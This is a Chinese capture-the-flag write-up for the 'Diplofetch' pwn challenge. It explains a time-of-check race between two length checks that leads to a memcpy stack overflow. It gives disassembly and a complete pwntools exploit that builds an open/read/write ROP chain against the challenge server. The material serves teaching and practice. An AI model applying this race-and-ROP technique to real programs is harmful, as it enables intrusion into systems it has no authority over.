---
title: "Diplofetch｜极客大挑战 WP"
date: "2026-12-12T00:00:00+08:00"
draft: false
summary: "第十七届极客大挑战 Pwn / Week3，Diplofetch 解题记录。"
description: "第十七届极客大挑战 · Pwn / Week3"
author: "Shamirsol / Stimecho"
categories: ["日常学习"]
tags: ["CTF", "Pwn", "极客大挑战"]
competition: "geek-17"
competition_order: 12
challenge: "Diplofetch"
discipline: "Pwn"
week: "Week3"
ShowToc: true
ShowPostNavLinks: true
---

开沙箱了，给路径了，ORW了

沙箱：

![Diplofetch 解题截图 1](e185e5a1b54968726bcc924a3b556cc5.png)

路径：

![Diplofetch 解题截图 2](99e31fc10e400ef9822eac11327a87a4.png)

保护&架构：

![Diplofetch 解题截图 3](0c46abcd455ea75951495f4b553d749b.png)

一切都在让我往ORW走

而三个漏洞串联出这题的flag:

1.**十六进制转字节没有边界检查**

选项 1 的 `stage_payload`（`0x4013e1`）把输入的十六进制字符串转成字节。关键代码：

```
4014a7: cmp  [rbp-0x618], 0x601   ; 长度检查:十六进制字符数 <= 0x601(奇数)
4014ae: jbe  4014c3
...
401525: add  rax, 0x404180        ; 写入目标 = task_payload (固定 0x404180)
40152b: mov  BYTE PTR [rax], dl   ; 每 2 个 hex 字符转 1 字节写进去
```

0x404180 就是全局数组 task_payload（符号表里 b task_payload）。每 2 个 hex 字符 = 1 字节，长度上限 0x601 个字符 ≈ 0x300 字节，而 task_payload 本身只有 0x300 字节（下一个符号 task_phase 在 0x404480，0x404480 - 0x404180 = 0x300）。所以这步本身不溢出，只是把数据备好。

2.**两个检查之间插了一次睡眠**

真正的漏洞在 validate_task（0x4016aa，选项 3 开线程跑的就是它）。它读两次 declared_length（全局变量，0x404020），两次检查之间隔着一个 nanosleep：

```
4016d0: mov  [rbp-0x40], eax      ; 第一次读 declared_length(初始 0x40)
4016dc: cmp  [rbp-0xa0], 0x40     ; 检查:<= 0x40 ?
4016e3: jbe  401709               ; 通过才继续
...
4017ea: call nanosleep            ; <-- 关键:检查完睡了一觉
...
4017fb: mov  eax, [0x404020]      ; 第二次读 declared_length
401809: cmp  [rbp-0x9c], 0x300    ; 检查:<= 0x300 ?
401813: jbe  401836               ; 通过就 memcpy
```

declared_length 的初始值在 .data段是 0x40（objdump -s -j .data里 0x404020 处是 40 00 00 00）所以第一次检查（<= 0x40）通过。然后线程睡过去。

主线程趁它睡着，用选项 2（set_length）把 declared_length 改成 768。set_length 自己的检查是 cmp 0x300（0x40165c），所以 768 = 0x300 正好是它能接受的最大值。

线程醒来，第二次检查（小于0x300）用新值 768 通过。于是：

3.**memcpy 把 768 字节拷进 0x40 的栈缓冲区**

```
401836: mov  edx, [rbp-0x9c]      ; edx = 768
40183c: lea  rax, [rbp-0x40]      ; 目标 = 栈上 [rbp-0x40](只有 0x40 字节)
401840: mov  esi, 0x404180        ; 源 = task_payload
401848: call memcpy               ; memcpy(rbp-0x40, task_payload, 768) -> 溢出
```

768 字节拷进一个 0x40 字节的栈缓冲区，返回地址被盖掉，程序rip被劫持，执行流转入ROP

而因为memcpy的目标到rbp有64字节，所以padding需要是64 + 8

就这些，本质掺了线程的ORW

exp:

```python
from pwn import *
context(arch = 'amd64' , os = 'Linux')
e = ELF('./chall')
io = remote('nc1.ctfplus.cn', 28866)

ret = e.sym['gadget_ret']
pop_rdi = e.sym['gadget_pop_rdi']
pop_rsi = e.sym['gadget_pop_rsi']
pop_rdx = e.sym['gadget_pop_rdx']
flag = e.sym['flag_path']
buf = e.sym['task_payload']

rop = flat(
    ret,
    pop_rdi, flag, pop_rsi, 0, pop_rdx, 0, e.plt['open'],
    pop_rdi, 3, pop_rsi, buf, pop_rdx, 0x100, e.plt['read'],
    pop_rdi, 1, pop_rsi, buf, pop_rdx, 0x100, e.plt['write'],
)
payload = b'A' * (0x40 + 8) + rop

io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'payload hex: ', payload.hex().encode())
io.sendlineafter(b'> ', b'3')
io.sendlineafter(b'> ', b'2')
io.sendline(b'768')
io.interactive()
```

因为上一题截图实在是腻歪了，所以这题我只想好好的敲点字，如果让学长看着不舒服的话我会表示歉意，只复制汇编的原因只是这个狡辩起来更通透些
